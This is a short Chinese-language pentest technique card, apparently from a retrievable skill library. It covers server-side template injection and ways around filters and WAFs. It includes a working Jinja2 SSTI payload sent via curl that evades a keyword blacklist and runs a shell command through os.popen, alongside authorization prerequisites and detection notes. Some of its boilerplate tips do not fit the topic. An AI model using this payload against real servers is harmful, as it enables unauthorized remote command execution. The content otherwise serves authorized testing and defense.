---
title: "SSTI：服务端模板注入"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "ssti,服务端模板注入,next-gen,appsec,ssti-bypass,md,服务端模板注入｜web应用安全·绕过阶段｜ssti,——,过滤,waf,绕过"
entry: "- 绕过后行为与直接利用一致，记录 WAF 拦截特征"
verified: false
sources: "HACKSEEK · next-gen/appsec/ssti-bypass.md"
---

# SSTI：服务端模板注入

> 域：Web应用安全 · 阶段：绕过 · 难度：进阶
> 定位：SSTI：服务端模板注入 —— 过滤/WAF 绕过

## 目标与场景
模板引擎执行表达式：从指纹识别到沙箱逃逸到 RCE 的阶梯。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# 黑名单绕过：attr 链/request 对象/编码拼接
curl -s "http://target/hello?name={{lipsum.__globals__['o''s'].popen('id').read()}}"
# 沙箱模板（SandboxedEnvironment）逃逸变体
```

## 验证方法
- 绕过后行为与直接利用一致，记录 WAF 拦截特征

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：ssti
- 用 skill_search 检索：bypass
- 用 skill_search 检索：WAF
